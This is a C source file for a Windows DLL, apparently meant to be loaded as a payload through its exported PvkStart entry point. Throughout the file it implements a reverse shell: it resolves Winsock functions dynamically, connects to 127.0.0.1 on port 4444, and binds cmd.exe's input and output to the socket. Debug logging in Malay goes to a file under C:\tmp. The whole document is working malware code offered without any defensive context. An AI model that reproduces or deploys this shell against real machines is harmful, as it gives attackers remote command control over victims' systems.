#include <windows.h>
static void lg(const char *s)
{
    HANDLE f = CreateFileA("C:\\tmp\\pavokwi\\rev2.txt", FILE_APPEND_DATA, FILE_SHARE_READ, 0, OPEN_ALWAYS, 0, 0);
    if (f != INVALID_HANDLE_VALUE) { DWORD w; WriteFile(f, s, lstrlenA(s), &w, 0); CloseHandle(f); }
}
__declspec(dllexport) BOOL WINAPI PvkStart(void *base, void *er)
{
    (void)er;
    lg("rev: masuk\r\n");
    unsigned char *p = (unsigned char *)base;
    { char q[96]; wsprintfA(q, "rev: base=%p b0=%02x b1=%02x\r\n", base, p[0], p[1]); lg(q); }
    HMODULE k = GetModuleHandleA("kernel32.dll");
    HMODULE w = LoadLibraryA("ws2_32.dll");
    lg("rev: lib ok\r\n");
    if (!k || !w) { lg("rev: lib gagal\r\n"); return FALSE; }
    typedef int   (__stdcall *pWSA)(WORD, void *);
    typedef void *( __stdcall *pSoc)(int, int, int);
    typedef int   (__stdcall *pCon)(void *, void *, int);
    typedef int   (__stdcall *pSen)(void *, const char *, int, int);
    typedef int   (__stdcall *pCls)(void *);
    typedef BOOL  (__stdcall *pProc)(void *, char *, void *, void *, BOOL, unsigned long, void *, char *, void *, void *);
    pWSA  WSA  = (pWSA )GetProcAddress(w, "WSAStartup");
    pSoc  sok  = (pSoc )GetProcAddress(w, "socket");
    pCon  con  = (pCon )GetProcAddress(w, "connect");
    pSen  sen  = (pSen )GetProcAddress(w, "send");
    pCls  cls  = (pCls )GetProcAddress(w, "closesocket");
    pProc cpr  = (pProc)GetProcAddress(k, "CreateProcessA");
    lg("rev: proc ok\r\n");
    char wd[512];
    { int wr = WSA(0x0202, wd); char q[96]; wsprintfA(q, "rev: WSAStartup=%d\r\n", wr); lg(q); }
    struct { short fam; unsigned short port; unsigned char ip[4]; unsigned char pad[8]; } sa = {0};
    sa.fam = 2; sa.port = 4444; sa.ip[0]=127; sa.ip[1]=0; sa.ip[2]=0; sa.ip[3]=1;
    { char q[128]; wsprintfA(q, "rev: socketfn=%p s=%d\r\n", (void*)sok, (int)sizeof(void*)); lg(q); }
    void *s = sok(2,1,0);
    { char q[96]; wsprintfA(q, "rev: sockethandle=%p err=%lu\r\n", s, s?0:GetLastError()); lg(q); }
    if (!s) { lg("rev: socket gagal\r\n"); return FALSE; }
    { unsigned char *q=(unsigned char*)&sa; char z[160];
      wsprintfA(z,"rev: sa %02x%02x %02x%02x %02x%02x%02x%02x\r\n", q[0],q[1],q[2],q[3],q[4],q[5],q[6],q[7]); lg(z); }
    int rc = con(s, &sa, 16);
    char b[96]; wsprintfA(b, "rev: connect rc=%d err=%lu\r\n", rc, rc ? GetLastError() : 0);
    lg(b);
    if (rc != 0) { cls(s); return FALSE; }
    sen(s, "pvk connected\r\n", 15, 0);
    lg("rev: hantar banner\r\n");
    STARTUPINFOA si = {0}; PROCESS_INFORMATION pi = {0};
    si.cb = sizeof si; si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)s;
    BOOL okc = cpr(0, (char *)"cmd.exe", 0,0, TRUE, 0,0,0, &si, &pi);
    wsprintfA(b, "rev: CreateProcess=%d err=%lu\r\n", okc, okc?0:GetLastError());
    lg(b);
    if (okc) { WaitForSingleObject(pi.hProcess, INFINITE); }
    cls(s);
    lg("rev: tamat\r\n");
    return TRUE;
}
